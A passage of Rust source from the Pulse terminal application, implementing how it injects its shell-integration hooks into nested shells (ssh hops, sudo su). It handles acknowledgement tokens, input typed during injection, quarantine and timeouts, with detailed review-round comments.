    ///     shell's), at its depth;
    ///   * it was read live (never a reattach's re-delivered past) from the
    ///     spawn running now, the one the injection's shell lives in;
    ///   * the payload is out (`AwaitInit`), and nothing acknowledged it
    ///     yet.
    ///
    /// R12 took any `init` at the depth, from anywhere (a replayed or
    /// reattach `init` included), in any phase. Returns whether it counted.
    fn nesthook_acknowledged(&self, id: Uuid, depth: Option<usize>, token: &str, gen: Option<u64>, live: bool, kind: Ack) -> bool {
        let now_gen = self.sessions.lock().get(&id).map(|s| s.gen);
        let accepted = {
            let mut map = self.nesthooks.lock();
            match map.get_mut(&id) {
                Some(e) => {
                    let own = HeldOwner::of(e).token;
                    let exact = live
                        && !token.is_empty()
                        && token == own
                        && depth.is_none_or(|d| d == e.depth)
                        && gen.is_some()
                        && gen == now_gen
                        && e.spawn_gen().is_none_or(|g| Some(g) == gen)
                        // R14 (Astra 4c): or still being written — a shell
                        // that read every line can answer before the writer
                        // records that it wrote them (`payload_written`).
                        && matches!(e.phase, Phase::AwaitInit { .. } | Phase::Payload)
                        && e.ack.is_none();
                    if exact {
                        e.ack = Some(kind);
                        e.acked_at = Some(Instant::now());
                        // R16 (Opus A R15-1): the spawn it was read from
                        // (`gen == now_gen`, checked above).
                        e.acked_gen = gen;
                        if kind == Ack::Hooks && matches!(e.phase, Phase::AwaitInit { .. }) {
                            e.phase = Phase::Hooked;
                        }
                        Some((e.depth, e.opener.clone()))
                    } else {
                        None
                    }
                }
                None => None,
            }
        };
        let Some((depth, opener)) = accepted else {
            log::debug!("terminal {id}: a nested acknowledgement ({kind:?}) that is not the live injection's own was ignored");
            return false;
        };
        match kind {
            Ack::Hooks => ninfo!("terminal {id}: nested shell hooked (depth {depth}, opener {opener}) — blocks, cwd and CLI attribution now live inside it"),
            Ack::NoHooks => ninfo!("terminal {id}: the nested shell at depth {depth} (opener {opener}) has no Pulse hooks (a shell the hook bodies do not fit, or a payload it could not evaluate) — anything held for it is released now, and it stays unhooked"),
        }
        if self.nested_reached(id) {
            ninfo!("terminal {id}: nested replay ladder reset — the nested shell is back");
        }
        true
    }

    /// What `reestablish` needs before typing the inner-CLI resume.
    pub(super) fn nesthook_state(&self, id: Uuid) -> NestState {
        // remote-persistence: while a typed promotion is due or in flight,
        // the nested shell is about to be REPLACED (exec into the holder's
        // attach client): the chain re-establish must wait, never type its
        // next step into it.
        if self.typed_promotion_pending(id) {
            return NestState::Pending;
        }
        match self.nesthooks.lock().get(&id).map(|e| e.phase) {
            None => NestState::Absent,
            Some(Phase::Hooked) => NestState::Hooked,
            Some(_) => NestState::Pending,
        }
    }

    /// Take the terminal's writer and write the payload (see
    /// `write_nesthook_payload_locked`).
    fn send_nesthook_payload(&self, id: Uuid, serial: Option<u64>, why: &str) {
        let Some(writer) = self.sessions.lock().get(&id).map(|s| s.writer.clone()) else {
            self.remove_nesthook_as(id, serial, Some("session gone before the payload could be written"));
            return;
        };
        #[cfg(test)]
        super::testpoint::hit_for("payload-writer", id);
        let ok = {
            // (Declared before the writer guard: dropped after it.)
            let _defer = LogDefer::new();
            let mut w = writer.lock();
            self.write_nesthook_payload_as(id, serial, &mut **w, why, None).0
        };
        self.flush_undelivered_notice(id);
        if !ok {
            nwarn!("terminal {id}: the PTY write failed mid-payload — the nested hook injection is abandoned");
        }
    }

    /// Write the four tagged payload lines (echo already suppressed by the
    /// reader line), then any input held for the user, and move to
    /// `AwaitInit` — all with the writer held, so nothing can land between
    /// them. False only when a write failed.
    ///
    /// The ERASE row is composed HERE, not at arm time: it targets the row
    /// the echoed reader line starts on, and that row can only be read off the
    /// mirror once the echo has actually landed — after any wrapping and any
    /// scrolling the terminal itself decided on.
    #[cfg(test)]
    fn write_nesthook_payload_locked(
        &self,
        id: Uuid,
        w: &mut (dyn Write + Send),
        why: &str,
    ) -> bool {
        self.write_nesthook_payload_as(id, None, w, why, None).0
    }

    /// The payload write of injection `serial` (None: the one in flight),
    /// with the writer held. Returns (no write failed, what became of the
    /// `overflow` chunk).
    ///
    /// R10: every lookup is of THAT entry (an injection armed or removed
    /// meanwhile is never written for, nor taken for this one). The held
    /// bytes and an `overflow` chunk (the bytes that outgrew the hold, with
    /// the owner captured when they were routed) are ONE delivery: one
    /// ownership verdict, taken after the payload's blocking writes, then
    /// one write. With the entry gone (removed, replaced) there is no
    /// payload: the chunk alone is judged, now, on its captured owner —
    /// unknown ownership discards it (R9 wrote it raw).
    ///
    /// R13 (Astra 9): the reader is typed here — its shell is parked in the
    /// reads — so no path leaves it so: a failed guard retires the entry
    /// through its neutral completion; a failed or partial payload write
    /// quarantines it; a stale step's empty body is removed only once it
    /// was written. Nothing here logs or publishes before the writer is
    /// released (R13, Neon 1 F5: the caller's `LogDefer`, `after_writer`).
    ///
    /// R14 (Astra 14): the chunk is counted where its fate is decided, and
    /// only there — `ChunkFate::Counted` tells the caller it was (R13 counted
    /// it here AND again in the caller on a failed payload).
    fn write_nesthook_payload_as(
        &self,
        id: Uuid,
        serial: Option<u64>,
        w: &mut (dyn Write + Send),
        why: &str,
        overflow: Option<(&HeldOwner, &[u8])>,
    ) -> (bool, ChunkFate) {
        let ours = |e: &NestHook| serial.is_none_or(|s| e.serial == s);
        let alone = |w: &mut (dyn Write + Send)| match overflow {
            None => ChunkFate::None,
            Some((o, chunk)) => self.deliver_overflow_alone(id, w, o, chunk),
        };
        let found = {
            let map = self.nesthooks.lock();
            // R16 (Neon 1 F4, Astra 1c): a terminal being deleted gets no
            // payload — asked in the SAME map hold as the entry (the
            // deletion marks it there before it removes the entry), under
            // the writer, before `take_payload`.
            if closing(id) {
                drop(map);
                return (true, alone(w));
            }
            match map.get(&id) {
                Some(e @ NestHook { phase: Phase::AwaitEcho { rtt, .. }, .. }) if ours(e) => {
                    Some((e.serial, e.inj.reader.clone(), *rtt, e.guard.clone(), e.upload.clone()))
                }
                // Already written, removed or replaced (the pump and a
                // held-input overflow can race to here; the writer lock
                // makes the second a no-op).
                _ => None,
            }
        };
        let Some((serial, reader, rtt, guard, upload)) = found else {
            return (true, alone(w));
        };
        let ours = |e: &NestHook| e.serial == serial;
        let ep = DiscardEp::Inject(serial);
        // G5: a late payload's episode must still be in front HERE, under
        // the writer, right before the payload is typed. Lost: nothing is
        // typed, and its held input is discarded (it was for that shell).
        let guard_gen = guard.as_ref().map(|g| g.gen);
        if let Some(g) = guard {
            if let Err(why) = self.payload_guard_check(id, &g) {
                // R13 (Astra 9): its reader IS typed. R12 dropped the entry
                // here: a shell still in front (consent revoked, say) stayed
                // parked in the reads, and the user's next lines became its
                // payload. It is retired like any other parked reader: its
                // neutral completion while its endpoint is open (quarantined
                // if that write fails), its held input on the ownership
                // verdict — which a failed guard never passes: discarded.
                let fate = match overflow {
                    Some((_, chunk)) => {
                        note_discard(id, chunk, ep, reason::UNOWNED);
                        ChunkFate::Counted
                    }
                    None => ChunkFate::None,
                };
                self.retire_entry_locked(id, serial, Some(w), &|| true);
                ninfo!("terminal {id}: late payload not typed — its shell is not in front any more ({why}); input held for it discarded");
                // J7: an upload step's episode is gone — THAT upload ends
                // NOW (in this writer hold), held input or not (its input
                // hold must not last 150 s); its log, status line and the
                // promotion's stand-down run once the writer is released.
                let removed = self.inband_guard_failed_locked(id, upload.as_ref().map(|(t, _)| t.as_str()));
                // (`inband_guard_failed_after` stands the payload down.)
                after_writer(id, AfterWriter::GuardFailed { removed, why });
                return (false, fate);
            }
        }
        // R11 (Astra 6): an upload step whose upload ended or moved on is
        // NOT typed — its script would start a reader no streamer feeds, and
        // the user's next input would reach it. The shell is parked in the
        // reads already: they get an EMPTY body (nothing runs), and the
        // entry ends after it (no shell will announce itself).
        let stale_step = upload.as_ref().is_some_and(|(tok, step)| !super::persist::inband_step_current(id, tok, *step, guard_gen));
        let erase_row = self.nesthook_erase_row(id, &reader);
        // (R16: and again in the hold that takes it — the guard check and
        // the mirror read above took no map.)
        let taken = self.nesthooks.lock().get_mut(&id).filter(|e| ours(e) && !closing(id)).and_then(|e| {
            let owner = HeldOwner::of(e);
            if stale_step {
                e.inj = bootstrap::nested_injection_with("");
            }
            e.take_payload(erase_row).map(|t| (t, owner))
        });
        let Some(((lines, mut held), owner)) = taken else {
            return (true, alone(w));
        };
        if stale_step {
            ninfo!("terminal {id}: an install step's payload replaced by an empty one — its upload ended or moved on");
        }
        ninfo!(
            "terminal {id}: nested hook payload written — {why} (link {})",
            match rtt {
                Some(r) => format!("{}ms measured", r.as_millis()),
                None => "unmeasured".to_string(),
            }
        );
        if erase_row.is_none() {
            ninfo!(
                "terminal {id}: the injected line stays visible — the mirror does not show it \
                 exactly where it was typed (wrapped off-screen, or the shell redrew)"
            );
        }
        let lines_ok = lines.iter().all(|l| write_line(w, l));
        #[cfg(test)]
        super::testpoint::hit_for("payload-written", id);
        if !lines_ok {
            // R13 (Astra 9 / 11): part of the payload may be in the reads,
            // which still wait for the rest: the entry stays, quarantined —
            // nothing more (payload, terminator, input) is written to it —
            // and what it held (and an overflowing chunk) is said, ONCE.
            // R14 (Astra 4c): it is still here to quarantine — `Payload`
            // is an exposed reader, which no removal takes without the
            // writer this write holds.
            self.quarantine(id, serial, "payload");
            let mut fate = ChunkFate::None;
            if let Some((_, chunk)) = overflow {
                held.extend_from_slice(chunk);
                fate = ChunkFate::Counted;
            }
            if !held.is_empty() {
                #[cfg(test)]
                TEST_HELD_DISCARDED.lock().insert(id, held.len());
                note_discard(id, &held, ep, reason::QUARANTINED);
            }
            return (false, fate);
        }
        let mut ok = true;
        let held_len = held.len();
        if let Some((_, chunk)) = overflow {
            held.extend_from_slice(chunk);
        }
        // M1: ownership is judged AGAIN here — the payload's writes block,
        // and the shell may have retired meanwhile (the payload itself is
        // token-guarded; held bytes are not). N2/R10: ONE verdict, after
        // every blocking write, for the held bytes AND an overflowing chunk,
        // then one write of both.
        let owned = self.held_owner(id, &owner, Release::AfterOwnPayload);
        // R12 (Astra 4): evidence that vouches only for an ACKNOWLEDGED
        // shell (the tab's spawn, an enclosing hop's ssh): the bytes stay
        // with the entry — later input queues behind them — until the
        // injected shell's own EXACT, LIVE acknowledgement (R13: its `init`
        // or its reader's "no hooks here" note, `nesthook_acknowledged`),
        // then the pump's release; a parent shell that took the no-op lines
        // instead never sends it, and the entry's end discards them. A step
        // with an empty body never announces itself: nothing to wait for.
        // R14 (Astra 4b): the wait the payload opened (`take_payload`) is
        // kept on the PHASE's need — whether anything is held or not (R13:
        // `!held.is_empty()`, so with nothing held the first chunk typed
        // before the acknowledgement went through `Open`).
        // (A typed ssh's own hop vouches by itself only with the typed lane
        // on — R14, Neon 1 R13-3: off, it waits like every other shell.)
        //
        // R15 (Astra 2a): the wait ENDS here only where the evidence needs
        // no acknowledgement — the bytes go out now on this verdict
        // (`owned`: a hop's own ssh, lane on) — or there is no shell to
        // acknowledge (a stale step's empty body). Anywhere else it stays
        // until the injected shell's exact, live acknowledgement (or its
        // "no hooks here" note) and the delivery decision that follows, or
        // until the entry's removal (a stand-down; R16: at INIT_TIMEOUT what
        // waited is discarded and the entry ends, `settle_unacknowledged`
        // — input typed AFTER the notice flows): held when that
        // acknowledgement can release it, DISCARDING when nothing ever could.
        // R14 tested whether the evidence COULD release and, when it could
        // not, ended the wait: `AwaitInit` is `Open`, and the first chunk
        // typed after the payload went raw, before any acknowledgement, to
        // whatever shell had taken the no-op lines.
        //
        // R16 (Opus A R15-1, the jump-host case): `Evidence::Unknown` (a
        // second ssh hop inside a Pulse ssh terminal) is HELD, not
        // discarded: the injected shell's exact, live acknowledgement and
        // the per-line verdict release it (`held_owner`), as they do a
        // `sudo su`'s — nothing is written before that acknowledgement.
        // DISCARDING is left to evidence no acknowledgement can ever vouch
        // for (`ack_could_release`): a hop's own ssh positively gone, a
        // guarded payload whose episode is unproven, a shell already known
        // to have left (and, at INIT_TIMEOUT, whatever still waits —
        // `settle_unacknowledged`).
        let own_hop = owner.evidence_for_release().own_hop(owner.depth) && super::persist::typed_lane_on(id);
        let can_ack = !owned && !stale_step && !own_hop && self.ack_could_release(id, &owner);
        let wait = if owned || stale_step {
            AckWait::No
        } else if can_ack {
            AckWait::Hold
        } else {
            AckWait::Discard
        };
        let retained = {
            let mut map = self.nesthooks.lock();
            match map.get_mut(&id).filter(|e| ours(e)) {
                Some(e) => {
                    // The reader is no longer exposed: every line is in.
                    e.payload_written(Instant::now());
                    e.waiting = wait;
                    if stale_step {
                        // Its empty body was the reads' completion: the
                        // entry ends now that it was written (R12 removed
                        // it before the write).
                        map.remove(&id);
                        false
                    } else if wait == AckWait::Hold {
                        e.held = std::mem::take(&mut held);
                        true
                    } else {
                        if wait == AckWait::Discard {
                            e.discard_why = reason::UNOWNED;
                        }
                        false
                    }
                }
                None => false,
            }
        };
        let mut fate = if overflow.is_some() { ChunkFate::Untouched } else { ChunkFate::None };
        if retained {
            if overflow.is_some() {
                fate = ChunkFate::Written;
            }
            ninfo!("terminal {id}: input held during the hook injection waits for the injected shell to acknowledge its payload");
        } else if !held.is_empty() {
            if overflow.is_some() {
                fate = ChunkFate::Counted;
            }
            if owned {
                let wrote = write_counted(w, &held);
                let written = wrote.ok();
                ok = written;
                if written && overflow.is_some() {
                    fate = ChunkFate::Written;
                }
                #[cfg(test)]
                TEST_PAYLOAD_HELD_WRITTEN.lock().insert(id, written);
                // R12 (Astra medium): the log says what the write did.
                if written {
                    ninfo!(
                        "terminal {id}: {} byte(s) of input held during the hook injection delivered after the payload",
                        held.len()
                    );
                } else {
                    // R15 (Astra 11): only what is known unsent is counted.
                    note_discard_keys(id, wrote.unsent_keys(&held), ep, reason::WRITE_FAILED);
                    nwarn!(
                        "terminal {id}: {} byte(s) of input held during the hook injection could NOT be delivered after the payload (the PTY write failed; {wrote:?})",
                        held.len()
                    );
                }
            } else {
                #[cfg(test)]
                TEST_HELD_DISCARDED.lock().insert(id, held_len);
                note_discard(id, &held, ep, reason::UNOWNED);
                ninfo!(
                    "terminal {id}: {held_len} byte(s) of input held during the hook injection (and {} that overflowed it) DISCARDED after the payload — the shell they were typed for is gone (or its ownership is unknown)",
                    held.len() - held_len
                );
            }
        }
        if !ok {
            // The payload is all out (the reads are satisfied); only the
            // held bytes' write failed: the injection ends.
            let mut map = self.nesthooks.lock();
            if map.get(&id).is_some_and(ours) {
                map.remove(&id);
            }
        }
        (ok, fate)
    }

    /// R10: an overflowing chunk whose injection is gone (removed or
    /// replaced since its route was decided — nothing of it is left to
    /// write before it): judged now, under the writer, on the owner
    /// captured with its route.
    ///
    /// R15 (Astra 11): a write that fails part-way counts what is known
    /// unsent HERE (`Counted`); not written at all: `Untouched` (the caller
    /// counts the chunk).
    fn deliver_overflow_alone(&self, id: Uuid, w: &mut (dyn Write + Send), owner: &HeldOwner, chunk: &[u8]) -> ChunkFate {
        if !self.held_owner(id, owner, Release::Elsewhere) {
            return ChunkFate::Untouched;
        }
        match write_counted(w, chunk) {
            Wrote::All => ChunkFate::Written,
            wrote => {
                note_discard_keys(id, wrote.unsent_keys(chunk), DiscardEp::Inject(owner.serial), reason::WRITE_FAILED);
                ChunkFate::Counted
            }
        }
    }

    /// The injection engine, riding the 250ms flush tick beside
    /// `pump_reestablish`.
    pub(super) fn pump_nesthook(self: &Arc<Self>) {
        /// (id, the entry's serial, its phase) rows read under one lock. R10:
        /// every step below acts on THAT entry only (by its serial) — never
        /// on another injection armed under the id since the row was read.
        type Row = (Uuid, u64, Phase, Option<Ack>);
        let now = Instant::now();
        // R14 (Opus A low): the shared upkeep ages discard notes out.
        if super::io_shared() {
            self.expire_discards(now);
        }
        let rows: Vec<Row> = {
            let map = self.nesthooks.lock();
            if map.is_empty() {
                return;
            }
            // R12 (CD-5): this lane's terminals only.
            map.iter().filter(|(id, _)| super::io_mine(**id)).map(|(id, e)| (*id, e.serial, e.phase, e.ack)).collect()
        };
        for (id, serial, phase, ack) in rows {
            // R12: a discard decided where no notice could be published
            // (under a writer) is said here at the latest, nothing held.
            self.flush_undelivered_notice(id);
            // A dead/asleep terminal ends the injection; its own relaunch
            // path re-arms from the re-established chain if one survives.
            let running = {
                let state = self.state.lock();
                state
                    .terminal(id)
                    .is_some_and(|t| t.status == TermStatus::Running && !t.asleep)
            };
            if !running {
                self.cancel_nesthook_as(id, serial, "terminal is no longer running");
                continue;
            }
            match phase {
                Phase::AwaitQuiet {
                    armed,
                    last_len,
                    last_change,
                    answer_from,
                } => {
                    let len = self.journal_len(id).unwrap_or(last_len);
                    if len != last_len {
                        // ABSOLUTE DEADLINE FIRST. Re-basing the quiescence
                        // clock and `continue`ing skipped `open_action`
                        // entirely, so a shell that never stops printing
                        // (a tail -f, a chatty MOTD loop, a progress bar)
                        // parked the injection forever: OPEN_TIMEOUT is
                        // evaluated inside the very call the `continue`
                        // jumped over. Rebase, then still ask — with
                        // quiet_for = 0, which can only ever return
                        // Wait or AbortTimeout.
                        self.rebase_nesthook(id, serial, len, now);
                        if growth_action(now.duration_since(armed)) == OpenAction::AbortTimeout
                        {
                            self.cancel_nesthook_as(id, serial,
                                "the nested shell never settled at a shell prompt",
                            );
                        }
                        continue;
                    }
                    let quiet_for = now.duration_since(last_change);
                    let settled = quiet_for >= OPEN_QUIET;
                    let alt = settled && self.terminal_is_alt(id);
                    let tail = if settled && !alt {
                        self.last_screen_line(id).unwrap_or_default()
                    } else {
                        String::new()
                    };
                    let cred = reestablish::credential_prompt_line(&tail);
                    // typed-ssh-nested: ONE definition of "that row is ssh's
                    // host-key question" — the composer's pre-shell auth
                    // classifier, reused verbatim (the same reuse discipline
                    // as `looks_like_shell_prompt` below).
                    let hostkey = matches!(
                        crate::gui::composer::detect_auth_prompt(&tail),
                        crate::gui::composer::AuthPrompt::HostKey
                    );
                    let at_prompt =
                        settled && !alt && !cred && !hostkey && self.cursor_row_is_prompt(id);
                    match open_action(
                        now.duration_since(armed),
                        quiet_for,
                        cred,
                        hostkey,
                        alt,
                        at_prompt,
                        answer_from.is_some(),
                    ) {
                        OpenAction::Wait | OpenAction::WaitForPrompt => {}
                        OpenAction::AbortCredential => {
                            // remote-persistence: the ONE stand-down a
                            // consented typed ssh may re-arm after (once the
                            // user has answered the prompt).
                            self.typed_note_credential_standdown(id);
                            self.cancel_nesthook_as(id, serial,
                                "a credential prompt is pending (hooks are never typed into one)",
                            )
                        }
                        OpenAction::AbortHostKey => self.cancel_nesthook_as(id, serial,
                            "the remote host's key is waiting to be confirmed — that answer is yours alone (nothing was typed)",
                        ),
                        OpenAction::AbortAlt => self.cancel_nesthook_as(id, serial,
                            "a full-screen program owns the terminal (no prompt to inject at)",
                        ),
                        OpenAction::AbortTimeout => self.cancel_nesthook_as(id, serial,
                            "the nested shell never settled at a shell prompt",
                        ),
                        OpenAction::Send => self.send_nesthook_reader(id, serial, len),
                    }
                }
                Phase::AwaitEcho { last_len, .. } => {
                    let len = self.journal_len(id).unwrap_or(last_len);
                    if len != last_len {
                        // ABSOLUTE DEADLINE FIRST — same defect, same shape:
                        // `echo_ready`'s deadline arm is documented to "fire
                        // even while output is still streaming", and the
                        // `continue` was the reason it never did. A shell
                        // parked in our `read` must never be left waiting.
                        // The first growth is also the link measurement.
                        self.rebase_nesthook(id, serial, len, now);
                        let overdue = self
                            .nesthooks
                            .lock()
                            .get(&id)
                            .is_some_and(|e| e.serial == serial && e.echo_overdue(now));
                        if overdue {
                            self.send_nesthook_payload(id, Some(serial), "the echo never settled by the deadline");
                        }
                        continue;
                    }
                    // A snapshot, so the mirror can be asked with no
                    // injection lock held (it takes the sessions and term
                    // locks).
                    let Some(e) = self.nesthooks.lock().get(&id).filter(|e| e.serial == serial).cloned() else {
                        continue;
                    };
                    let due = e.echo_due(now, || self.nesthook_erase_row(id, &e.inj.reader).is_some());
                    if let Some(why) = due {
                        self.send_nesthook_payload(id, Some(serial), why);
                    }
                }
                Phase::AwaitInit { sent } => {
                    if ack == Some(Ack::NoHooks) {
                        // R13 (Opus A R12-1): the injected shell said it has
                        // no hooks for Pulse: what waits for it goes now,
                        // and the injection stands down (R12 froze its input
                        // for INIT_TIMEOUT, then discarded it).
                        self.release_acknowledged(id, serial);
                    } else if ack.is_none() {
                        // R16 (Astra 1b HIGH): INIT_TIMEOUT, and a known
                        // endpoint close, while input waits for the
                        // acknowledgement (`settle_unacknowledged`).
                        self.settle_unacknowledged(id, serial, sent, now);
                    }
                }
                Phase::Hooked => self.release_acknowledged(id, serial),
                // R14: its payload writer (holding the writer) ends it.
                Phase::Payload => {}
                Phase::Quarantined => self.lift_quarantine(id, serial),
            }
        }
    }

    /// R12 (Astra 4): the injected shell acknowledged its payload. R13
    /// (Astra 8): EXACTLY and LIVE (`nesthook_acknowledged`: its own token,
    /// read from the running spawn, after the payload) — `Ack::Hooks` (its
    /// `init`) or `Ack::NoHooks` (its reader's "no hooks here" note). Input
    /// waiting for it goes now, under the writer, on the ownership verdict
    /// at `Release::Acknowledged` (its token still in front at its depth,
    /// the nested world open, its spawn and transport) — judged at THIS
    /// write: a shell that acknowledged and then left (its parent's prompt
    /// retired its token) never receives it; it is discarded and said. A
    /// `Hooked` entry with no acknowledgement (a typed reattach's marker)
    /// releases nothing: what waits is discarded. The wait ends either way,
    /// and a `NoHooks` injection stands down in the same writer hold.
    fn release_acknowledged(&self, id: Uuid, serial: u64) {
        let pending = self.nesthooks.lock().get(&id).is_some_and(|e| {
            e.serial == serial && (e.waiting != AckWait::No || e.ack == Some(Ack::NoHooks)) && (e.ack.is_some() || matches!(e.phase, Phase::Hooked))
        });
        if !pending {
            return;
        }
        let Some(writer) = self.sessions.lock().get(&id).map(|s| s.writer.clone()) else {
            self.cancel_nesthook_as(id, serial, "session gone before the input held for the nested shell could be written");
            return;
        };
        // (Declared before the writer guard: dropped after it.)
        let defer = LogDefer::new();
        let mut w = writer.lock();
        let taken = {
            let map = self.nesthooks.lock();
            map.get(&id)
                .filter(|e| e.serial == serial && (e.ack.is_some() || matches!(e.phase, Phase::Hooked)))
                .map(|e| (HeldOwner::of(e), e.ack.is_some() && e.acked_at.is_some(), e.drain_mark, e.ack == Some(Ack::NoHooks)))
        };
        let Some((owner, acked, mut mark, stand_down)) = taken else { return };
        // R14 (Astra 4a): the entry (and its wait) stays while its input is
        // written: what is not written yet is still its, and later input
        // still queues behind it. A shell's acknowledgement with no time
        // never happens; none at all (a typed reattach's marker) releases
        // nothing.
        let held = self.nesthooks.lock().get_mut(&id).filter(|e| e.serial == serial).map(|e| std::mem::take(&mut e.held)).unwrap_or_default();
        let rest = self.deliver_delayed_locked(id, &owner, acked.then_some(&mut mark), held, Some(&mut **w), true);
        let stood_down = {
            let mut map = self.nesthooks.lock();
            match (map.get_mut(&id).filter(|e| e.serial == serial), rest) {
                // The ingest is behind: the rest waits for the next tick,
                // AHEAD of anything (nothing could be typed meanwhile: the
                // writer is held) — R15: for the watermark it waits for.
                (Some(e), Some(mut r)) => {
                    r.extend_from_slice(&e.held);
                    e.held = r;
                    e.drain_mark = mark;
                    false
                }
                (Some(e), None) => {
                    e.waiting = AckWait::No;
                    e.drain_mark = None;
                    if stand_down {
                        map.remove(&id);
                    }
                    stand_down
                }
                // Removed meanwhile (a deleted terminal): nothing to keep.
                (None, Some(r)) => {
                    note_discard(id, &r, DiscardEp::Inject(serial), reason::OWNER_LEFT);
                    false
                }
                (None, None) => false,
            }
        };
        drop(w);
        drop(defer);
        if stood_down {
            ninfo!("terminal {id}: nested hook injection stood down — the nested shell has no Pulse hooks; it stays unhooked");
        }
        self.flush_undelivered_notice(id);
    }

    /// R16 (Astra 1b HIGH; LEAD DECISION R16 — never brick the terminal):
    /// injection `serial`, whose payload is out (written at `sent`) and
    /// whose shell has NOT acknowledged it (`AwaitInit`, no `ack`):
    ///   * nothing waits for an acknowledgement (`AckWait::No`: the bytes
    ///     went out on a hop's own ssh, typed lane on — input was already
    ///     open on that evidence): INIT_TIMEOUT stands it down, as before;
    ///   * input waits, and the shell it was for is KNOWN gone (its
    ///     endpoint closed: its token no longer in front — the shell before
    ///     it printed its prompt —, the nested world closed, the spawn
    ///     replaced, its watched ssh ended): the entry ends now, what it
    ///     held is DISCARDED (`owner-left`), and input flows to the shell
    ///     that took the tty back;
    ///   * input waits and INIT_TIMEOUT passed: everything held up to this
    ///     moment is DISCARDED and said (`unowned`) — it was typed while
    ///     nothing vouched for its reader, so it is never released raw (R15
    ///     handed it to the removal's ownership verdict) — the stand-down
    ///     effects (an upload step's end, a late payload's stand-down) run
    ///     once, and the entry ENDS: input typed after the timeout notice
    ///     goes to the PTY as in any terminal (the user sees what is in
    ///     front). Every payload line was written (`AwaitInit`), so no
    ///     reader of ours is parked in its reads; a quarantined one is
    ///     bounded on its own (`lift_quarantine`). A late exact
    ///     acknowledgement finds no entry: ignored, nothing retro-released.
    ///
    /// The lead's decision on the first R16 draft (a discard guard kept
    /// until an approved end): a nested shell that never acknowledges
    /// (csh/tcsh — a FreeBSD root shell —, a broken rc) must never leave the
    /// user unable to type `exit` or Ctrl+D; that guard bricked the tab.
    fn settle_unacknowledged(&self, id: Uuid, serial: u64, sent: Instant, now: Instant) {
        let unacked = |e: &NestHook| e.serial == serial && e.ack.is_none() && matches!(e.phase, Phase::AwaitInit { .. });
        let snap = self.nesthooks.lock().get(&id).filter(|e| unacked(e)).map(|e| (HeldOwner::of(e), e.waiting));
        let Some((owner, waiting)) = snap else { return };
        let expired = now.duration_since(sent) >= INIT_TIMEOUT;
        if waiting == AckWait::No {
            if expired {
                // Graceful skip: the shell family is one we do not hook, or
                // the reader never ran. The terminal is EXACTLY as it was —
                // the honest degrade, not a silent one.
                self.cancel_nesthook_as(id, serial, "the nested shell never reported its hooks (unknown shell family, or no base64) — it stays unhooked");
            }
            return;
        }
        // (No lock held. A known-closed endpoint never reopens — a popped
        // token, a closed world, a replaced spawn, an ended process stay so
        // — so it is judged before the hold that acts on it.)
        let closed = !self.endpoint_open(id, &owner);
        if !closed && !expired {
            return;
        }
        let (held, upload, guarded) = {
            let mut map = self.nesthooks.lock();
            let Some(e) = map.get_mut(&id).filter(|e| unacked(e)) else { return };
            let held = std::mem::take(&mut e.held);
            let out = (held, e.upload.take(), e.guard.is_some());
            map.remove(&id);
            out
        };
        if !held.is_empty() {
            #[cfg(test)]
            TEST_HELD_DISCARDED.lock().insert(id, held.len());
            note_discard(id, &held, DiscardEp::Inject(serial), if closed { reason::OWNER_LEFT } else { reason::UNOWNED });
        }
        if closed {
            ninfo!(
                "terminal {id}: nested hook injection stopped at depth {} — the shell it was for left before acknowledging its payload ({} held byte(s) discarded); input flows to the shell in front",
                owner.depth,
                held.len()
            );
        } else {
            ninfo!(
                "terminal {id}: nested hook injection stopped at depth {} — the nested shell never reported its hooks (unknown shell family, or no base64); it stays unhooked. {} byte(s) typed while nothing vouched for its reader were DISCARDED; input typed from now on goes to the terminal as usual",
                owner.depth,
                held.len()
            );
        }
        // An upload step's injection stood down: THAT upload ends (its own
        // hold on its own proof); a late payload stood down.
        if let Some((tok, _)) = upload {
            self.inband_injection_stopped_for(id, &tok);
        }
        if guarded {
            self.persist_payload_stopped(id);
        }
        self.flush_undelivered_notice(id);
    }

    /// TEST ONLY (R16): terminal `id`'s injection in flight wrote its
    /// payload `by` earlier (INIT_TIMEOUT's clock).
    #[cfg(test)]
    pub(super) fn test_age_payload(&self, id: Uuid, by: Duration) {
        if let Some(e) = self.nesthooks.lock().get_mut(&id) {
            if let Phase::AwaitInit { sent } = &mut e.phase {
                if let Some(t) = sent.checked_sub(by) {
                    *sent = t;
                }
            }
        }
    }

    /// R13 (Astra 9): a quarantined entry ends once its endpoint is known
    /// closed (judged under the writer: its token no longer in front, the
    /// nested world closed, the spawn replaced or gone, its transport
    /// ended) — then nothing is left parked to protect.
    ///
    /// R16 (LEAD DECISION — never brick the terminal): or once it has been
    /// quarantined for `QUARANTINE_MAX`. A reader whose write failed
    /// part-way cannot be given its neutral completion (nothing more is
    /// written to it), and nothing proves its reads were satisfied: input is
    /// discarded (and said) for a bounded period, then the entry ends and
    /// input flows as in any terminal (its reads take at most what they
    /// still wait for, and evaluate nothing untagged). R13-R15 held it
    /// until the endpoint was known closed — never, for a shell that stays.
    fn lift_quarantine(&self, id: Uuid, serial: u64) {
        self.remove_nesthook_as(id, Some(serial), None);
        let expired = {
            let mut map = self.nesthooks.lock();
            let due = map.get(&id).is_some_and(|e| {
                e.serial == serial && matches!(e.phase, Phase::Quarantined) && e.quarantined_at.is_some_and(|t| t.elapsed() >= QUARANTINE_MAX)
            });
            if due {
                map.remove(&id);
            }
            due
        };
        if expired {
            ninfo!(
                "terminal {id}: the reader whose write failed was not confirmed finished within {}s — input for this terminal flows again",
                QUARANTINE_MAX.as_secs()
            );
        } else if self.nesthooks.lock().get(&id).is_none_or(|e| e.serial != serial) {
            ninfo!("terminal {id}: the reader whose write failed is gone — input for this terminal flows again");
        }
    }

    /// TEST ONLY (R16): an injection for the depth-1 shell carrying `token`
    /// of spawn `gen` whose payload is out (just now) and whose
    /// acknowledgement is awaited, input waiting for it — as the payload
    /// writer leaves a `sudo su`'s.
    #[cfg(test)]
    pub(super) fn test_unacked_injection(&self, id: Uuid, gen: u64, token: &str) {
        let now = Instant::now();
        let mut e = NestHook::new(1, bootstrap::nested_injection(token), "sudo su", 0, now);
        e.token = token.into();
        e.evidence = Evidence::Spawn(gen);
        e.phase = Phase::AwaitInit { sent: now };
        e.waiting = AckWait::Hold;
        self.nesthooks.lock().insert(id, e);
    }

    /// TEST ONLY (R16): terminal `id`'s quarantined reader was quarantined
    /// `by` earlier.
    #[cfg(test)]
    pub(super) fn test_age_quarantine(&self, id: Uuid, by: Duration) {
        if let Some(e) = self.nesthooks.lock().get_mut(&id) {
            e.quarantined_at = e.quarantined_at.and_then(|t| t.checked_sub(by));
        }
    }

